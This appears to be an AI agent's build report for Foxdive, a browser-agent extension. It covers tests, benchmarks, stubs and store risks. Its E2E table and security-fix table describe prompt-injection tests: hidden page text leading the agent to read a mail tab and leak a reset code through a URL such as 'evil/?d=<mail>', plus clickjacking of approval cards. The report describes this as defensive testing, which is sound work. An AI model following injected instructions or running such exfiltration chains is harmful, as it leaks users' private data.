# Foxdive 0.1.0 — build report

Date: 2026-12-18. Everything below was run on the build VM (8 × AMD EPYC 7B12, 31 GB, Linux, Node 22.24, no GPU). Nothing was published or pushed.

## What works, with evidence

### Gate: `npm run ci:local` passes

lint (oxlint, 0 warnings) → typecheck (TypeScript strict) → build → unit tests (**22/22**) → zips → addons-linter (**0 errors**, 3 warnings, see below) → E2E (**24/24**: 11 checks × Chromium and Firefox, plus 2 web-mount checks) → web demo E2E (**15/15**, see `web/REPORT.md`). Last run: `npm run ci:local` with Firefox from PATH → exit 0 (2026-12-18, after the security fixes below). The build now runs before the unit tests; before, `npm test` ran against the previous build in `dist/lib`.

### E2E — `artifacts/e2e.json`, screenshots in `artifacts/shots/`

The built extension, loaded in a fresh profile, with the scripted planner on the bundled fixture pages. The same 11 checks run in **Chromium 161** (Playwright) and **Firefox 162** (Puppeteer over WebDriver BiDi, via create-foxkit). Approve, Deny and Resume are clicked with real mouse input at the overlay's real coordinates, because the overlay accepts only trusted clicks.

| Check | What it proves | Chromium | Firefox |
|---|---|---|---|
| `pay` | Search → add to cart → checkout (new page) → fill 4 fields → "Place order" shows a **pay** approval card with the amount ($12.00), the form data and the masked card (`•••• 4242`); a real click on Approve redeems the foxgate token; the order page confirms; spent = 1200 cents; `user.approve` is in the log | PASS | PASS |
| `cap` | With a $10 cap, the $12 payment is refused with no card; the page stays on checkout; `blocked` is in the log | PASS | PASS |
| `sendMultiTab` | Opens the FAQ on a second site in a new tab, extracts the plans table, closes the tab, fills the contact form, and "Send message" shows a **send** card; Deny → nothing sent, `user.deny` logged; the extracted table reached the model; a second run with Approve sends once. After the extract the task is tainted, so each typed field asks first (approved in the test) | PASS | PASS |
| `shield` | On a page with 3 hidden injection traps and 1 visible one: no hidden trap text reaches the model; the visible one arrives wrapped in `<untrusted-data>`; the "Delete account" click it asks for needs a **danger** approval (denied) and does not happen; a `shield` entry is logged | PASS | PASS |
| `exfil` | Hidden text on an article page; the plan switches to a mail tab the task did not open, extracts it, then navigates to `…/faq.html?d=Reset%20code%20739-201`. The first prompt lists no other tab (the mail title is absent); the switch shows a card with the mail tab's URL (approved, as a fooled user would); the navigate then shows a card with the **full URL** (denied); no tab ever loads the `?d=` URL | PASS | PASS |
| `clickjack` | The page keeps setting `opacity:0` on Foxdive's host: the approval is cancelled as soon as the card opens and nothing is sent. Second run, the page fades `<html>` instead: a real click on Approve does not count (caption says why), Deny ends it, nothing is sent | PASS | PASS |
| `chatEnter` | A chat page with no form, Enter-to-send and an icon send button: `type` with `enter:true`, `press Enter` and a click on the icon button each show a **send** card with the message text (the 2nd one is 270 characters, shown in full); only the approved `press Enter` sends, and it lands in the message box even though focus moved to the card | PASS | PASS |
| `takeover` | During a run, a real mouse move pauses the agent (median shown in `e2e.json`), the paused card appears, Resume finishes the task | PASS | PASS |
| `escEsc` | Esc, Esc within 1 s stops the run (well under 1 s); `user.stop` logged | PASS | PASS |
| `voice` | Partial transcripts start an early run: it **points** while the user "talks" but holds the click (cart stays 0); the final transcript releases the click; a changed request cancels the early run (`voice.commit`, `voice.cancel` logged) | PASS | PASS |
| `logVerify` | The Activity panel verifies the foxtrail log; after one entry is edited in IndexedDB, Verify reports the exact bad entry | PASS | PASS |
| `web mountOnDocument` / `mountOnIframe` | `foxdive/web` (`mountFoxdive`) runs the agent and overlay on a plain page and in an iframe across a navigation, no extension | PASS | — |

I looked at every screenshot. Things I fixed after looking: the approval card covered the command bar and the state badge; captions ran together on one line and were cut off; annotation notes wrapped one word per line; the goal text vanished from the bar after a navigation; the paused card was captured mid-fade; the card number was shown in plain text in the captions (now masked in captions, the log and the model's snapshot).

### Bench — `artifacts/bench.json`, tables in README

Measured on the build VM, headless Chromium 161, medians (full tables in README):

- **Perception, in the page:** full snapshot 0.1–0.2 ms on normal pages (5–12 elements), 11 ms on a 400-row inbox (capped at 250 elements, ~3.4k tokens); a diff after a change 0.2–0.7 ms; an unchanged page ≈0 ms (MutationObserver). The full shield scan is 1–2 ms on normal pages and 127 ms on the inbox (hence the 40 ms budget in the step loop).
- **Through the extension, scripted planner** (messaging, real clicks, typing, settle): first action 26–28 ms after the goal starts on normal pages, 85 ms on the inbox; 15 steps/s for a 9-step checkout including one approval click, 38 steps/s for filling a form, 8.6 steps/s on the inbox; 15/15 runs succeeded.
- **Real models, Ollama on CPU (no GPU), 3 runs per goal:** `qwen3:1.7b` 6/6 (first token 2.2–3.1 s, first action 2.9–3.5 s, total ~5.8 s); `qwen3:0.6b` 0/6 (it copies the prompt's example). The model dominates the time; Foxdive's per-step overhead is milliseconds.
- **Control latency (E2E):** a mouse move pauses the agent in 50–124 ms; Esc Esc stops it ~20–30 ms after the second Esc (170–177 ms from the first, including the test's 150 ms gap); after the final voice transcript the held click runs in 62–67 ms.
- **Not measured:** cloud presets (no keys), the in-browser model, any GPU.

### `foxdive try`

Run under Xvfb: `foxdive try` started Firefox 162 through web-ext with the extension installed as a temporary add-on in a fresh profile and opened the demo shop; `foxdive try --chrome` started Chromium with the extension. (Smoke test only: the process starts and installs; I did not drive the page in that mode.)

## Security review fixes (2026-12-18)

An independent review found ten defects. For each Critical/Major one I first added a test that failed on the old code (shown failing), then fixed it. Unit tests: `tests/security.test.mjs`; E2E: `e2e/checks.mjs`, pages in `fixtures/` (`attack.html`, `mail.html`, `clickjack.html`, `chat.html`).

| # | Defect | Fix | Test (failed before → passes now) |
|---|---|---|---|
| 1 Critical | `navigate` and `tab` skipped the gate; `read`/`extract` ran unapproved; `tab switch` took any id; the model saw 8 tab titles. Hidden text could chain *switch to mail → extract → navigate to `evil/?d=<mail>`* | The agent marks the task **tainted** after any `read`/`extract`/`ask` result and after a switch to a tab the task did not start on or open. While tainted, `navigate`, `tab open`, `type` and clicks that leave the origin go through foxgate as *send*; the card shows the full URL or text. Switching to a tab the task did not open always asks (card shows its URL). The model sees only the task's own tabs, plus tabs the goal names. `tab close` returns only to a tab of the task | Unit: 5 tests (4 failed before). E2E `exfil`: before, no card ever appeared (timed out) |
| 2 Major | Page JS could fade the overlay host and put a fake button under Approve | Host style forced from inside the shadow root (`adoptedStyleSheets` plus a `<style>`, `:host{…!important}`), which beats the page's inline `!important`; Approve counts only ≥600 ms after the card opens, with the host connected, `checkVisibility` true, opacity 1 and no transform/filter/clip/mask/blend on the host and its ancestors, and `elementFromPoint` through the shadow root on the button; a change to the host's attributes (or its removal) while a card waits cancels the approval | E2E `clickjack`: before, the hidden card was approved and the entry sent (`sent: "1"`) |
| 3 Major | Enter in chat boxes and icon send buttons sent with no approval | `press Enter` / `type … enter:true` on a textarea, contenteditable or `role=textbox` is *send*, with the text on the card; a button with no visible text next to a message box, or titled send/post/reply/submit, is *send* | E2E `chatEnter`: before, 0 cards and all 3 messages sent |
| 4 | An approved `press Enter` always failed (focus was on the card) | `classify` binds the focused element's ref; the approved press targets that ref | E2E `chatEnter` (`approvedPressRan`) |
| 5 | Approval bound the element only | `act()` classifies again and refuses if the amount, fields, target or off-site URL changed | Covered by the `pay`/`sendMultiTab`/`chatEnter` runs passing (no dedicated change-after-approval test) |
| 6 | Field values cut at 200 characters on the card | No cut; the card's box scrolls | E2E `chatEnter` (270-character message shown in full) |
| 7 | Provider fetches followed redirects with the key header | `redirect: "error"` on all three provider kinds | Unit (failed before) |
| 8 | The background accepted every message from anyone | Content scripts may send only the bar's ops (`hello`, `submit`, `stop`, `resume`, `takeover`, `voice`, `voice-window`) and only for their own tab; everything else only from extension pages (`sender.url` starts with `runtime.getURL("")`). The offscreen model port refuses senders with a tab | Unit on `extension/policy.ts` |
| 9 | API keys in `storage.local` were readable by content scripts | Keys moved to their own storage key (`foxdive-keys`, migrated on first load); the content script never calls storage. Limit, documented: browsers do not restrict `storage.local` to trusted contexts (`setAccessLevel` is for `storage.session` only) | Unit: the built `content.js` has no storage call and no key name |
| 10 | Ollama/llama-server with a remote base URL skipped the cloud consent | Any non-loopback base URL counts as cloud (`extension/cloud.ts`, `isLocalURL`); Settings asks Firefox when you pick the preset or change the URL, and the background refuses to start without it | Unit |

Side effects to know: after a task reads a page, every typed field asks (noisy on long forms, by design of the rule); the web demo E2E now waits 700 ms before clicking Approve. Remaining gap (README "Limits"): a page element drawn over the card with `pointer-events: none` cannot be detected by hit-testing.

## Bugs found and fixed while testing

- Takeover was ignored for the first 1.2 s after any page load (a grace-period timestamp started at 0).
- A "Checkout" link was classified as a payment (foxpaw's money words include "check out") and blocked for having no price. Links and "go to checkout" buttons are now navigation; Pay / Place order / Buy are payments.
- The shield's full scan took ~140 ms on a 2,000-cell page and re-ran after every change. It now has a 40 ms budget in the step loop, re-scans at most every 1.5 s, and always scans fully before page text is read (`read`, `extract`).
- Small local models: placeholder refs (`"ref":N`) and stray quotes (`"ref":15"`) broke parsing; a batched `finish` could run after a failed step; a button whose `aria-label` stayed the same after the click looked unchanged, so models clicked it again; `textbox:email` confused a 1.7B model. All fixed generically (parser repair, guard, `shows "…"` hint, `(email)` hint).
- (Found by the web demo E2E) `Agent.stop()` while paused left the resolved pause in place, and `waitIfPaused()` spun on it forever, freezing the page or background (Esc Esc = pause, then stop). Fixed; unit test in a worker with a time limit.
- (Found by the web demo E2E) One Esc within the first second of a page load counted as Esc Esc (`lastEsc` started at 0, and `performance.now()` restarts per document). Fixed.
- A pointing label could appear after Stop; page-top annotation notes covered their target; old captions were see-through. Fixed in the overlay.
- The bench auto-approved every card; it now approves only what the goal asks for and denies the rest (this is how I found that `qwen3:1.7b` tries to send a form it was told not to send — Foxdive's card stopped it).

## What is stubbed, partial or untested

- **Vision fallback** for canvas pages: not built.
- **In-browser planner** (Transformers.js, Qwen3-0.6B, WebGPU/WASM, Chrome offscreen document): implemented and hash-pinned (from foxmate), **never run** here — it downloads ~500 MB and this VM has no GPU. Treat it as untested.
- **Whisper voice window** (foxvoice): implemented, **not E2E-tested** (needs a microphone and a model download).
- **Web Speech API** push-to-talk in the page: implemented; the E2E drives the same pipeline with injected transcripts, not real speech.
- **Cloud presets** (Cerebras, Groq, Anthropic, Gemini): implemented from the providers' docs (checked 2026-12-18), **not run live** — no keys were available. (The VM had an Anthropic key for the build tool itself; it required a workspace header and I did not use it for the product.)
- **Spoken replies** (speechSynthesis), **ask-user card**, **annotate arrows**, **drag**: implemented, only lightly exercised (annotate note is in the shield E2E).
- **Options "Test the model" button**: implemented, not tested.
- iframes, shadow DOM, clickable `div`s with JS-only listeners: not supported.
- Only one task at a time.

## Known risks for store review

1. **Broad host access** (`http://*/*`, `https://*/*`) plus a content script on every page. Needed to act on any page the user asks, in tabs it opens, and to call the chosen model provider. Justification is in `store/listing.md`. Expect questions on CWS.
2. **Data collection declaration (Firefox) — done.** `required: ["none"]` (true for the default path: scripted, Ollama, llama-server and in-browser presets send nothing) plus `optional: ["websiteContent"]`. Picking a cloud preset in Settings calls `browser.permissions.request({ data_collection: ["websiteContent"] })` from the change handler (`extension/consent.ts`); if refused, the local preset stays selected. The background refuses to start a cloud task without the permission. README, privacy policy, store listing and PUBLISHING say this plainly. The request flow was not E2E-tested (it needs a real permission prompt); addons-linter accepts the manifest. For the Chrome Web Store, PUBLISHING suggests declaring "Website content" (owner's call).
3. **Bundled third-party code with eval-like constructs.** addons-linter warnings (0 errors): `DANGEROUS_EVAL` in `ort/ort-wasm-simd-threaded.asyncify.mjs` and `browser-model.js` (Transformers.js), and a dynamic `import()` in `browser-model.js`. Both load only when the user picks the in-browser model or opens the voice window. CSP is `script-src 'self' 'wasm-unsafe-eval'`. AMO will need the source archive (`npm run source-archive`).
4. **Size:** each zip is ~7.3 MB, almost all ONNX Runtime WASM (26 MB unpacked) for the optional in-browser model. The always-loaded code is small (content.js ~100 KB, background.js ~125 KB, not minified).
5. **`anthropic-dangerous-direct-browser-access`**: the Claude preset calls the API from the browser with the user's own key, which Anthropic allows only with this header. Documented in README.
6. **Chrome service worker lifetime:** a task waiting a long time on an approval card could be cut off when Chrome stops the worker. Not observed in tests (approvals were seconds).
7. **Synthetic events:** some sites check `isTrusted`; Foxdive will fail there rather than escalate (no `debugger` permission).
8. **Engines:** `package.json` says Node ≥ 22 as asked; the fox* dependencies declare Node ≥ 24, so npm on Node 22 prints EBADENGINE warnings (install still works; the CLI and bench ran on Node 22.24).
9. **Author identity — done.** `LICENSE` and `package.json` name Pooria Arab, the same holder as foxmate. Repository URLs and the gecko id still use `itsryanarmani` (the GitHub account).
10. Store links in README are placeholders.

## Layout

```
src/          core: snapshot, streaming parser, agent loop, providers, safety, shield, trail, memory, overlay, mount
extension/    MV3 sources (background, content, options, voice window, offscreen, in-browser model, manifest)
cli/          foxdive try | bench | demo
e2e/          checks (shared), Chromium and Firefox adapters, web-mount checks, runner
fixtures/     demo/test pages + tiny static server
tests/        node:test unit tests
web/          the static web demo (FOTW prototype wrapper + demo app), its E2E, shots and videos
store/        listing copy, privacy policy, 1280×800 screenshots
scripts/      build, lint, icons, source archive, bench → README
```
